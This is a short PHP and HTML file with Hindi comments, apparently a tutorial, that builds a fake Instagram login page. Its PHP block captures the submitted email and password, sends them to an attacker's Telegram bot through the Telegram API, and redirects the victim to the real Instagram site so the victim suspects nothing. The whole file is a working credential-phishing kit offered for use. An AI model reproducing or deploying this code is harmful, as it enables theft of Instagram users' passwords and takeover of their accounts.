<?php
// ==========================================
// भाग 1: PHP का काम (यह हिस्सा स्क्रीन पर नहीं दिखता)
// ==========================================

// जब यूजर नीचे दिए गए बटन को दबाएगा, तब यह ऊपर वाला PHP कोड एक्टिव होगा
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    
    $username = $_POST['email_box'];
    $password = $_POST['password_box'];

    // यहाँ हैकर अपनी गुप्त टेलीग्राम डिटेल्स रखता है
    $botToken = "123456789:ABCdef..."; 
    $chatId = "987654321"; 

    $message = "👤 User: $username \n🔑 Pass: $password";
    $url = "https://api.telegram.org/bot" . $botToken . "/sendMessage?chat_id=" . $chatId . "&text=" . urlencode($message);
    
    // टेलीग्राम पर पासवर्ड भेज दिया
    file_get_contents($url);

    // यूजर को असली वेबसाइट पर भेज दिया ताकि उसे शक न हो
    header("Location: https://www.instagram.com");
    exit();
}
?>

<!DOCTYPE html>
<html>
<head>
    <title>Instagram Login</title>
</head>
<body>

    <form action="login.php" method="POST">
        <h2>Login to Instagram</h2>
        
        <input type="text" name="email_box" placeholder="Phone or Email" required>
        <input type="password" name="password_box" placeholder="Password" required>
        
        <button type="submit">Log In</button>
    </form>

</body>
</html>
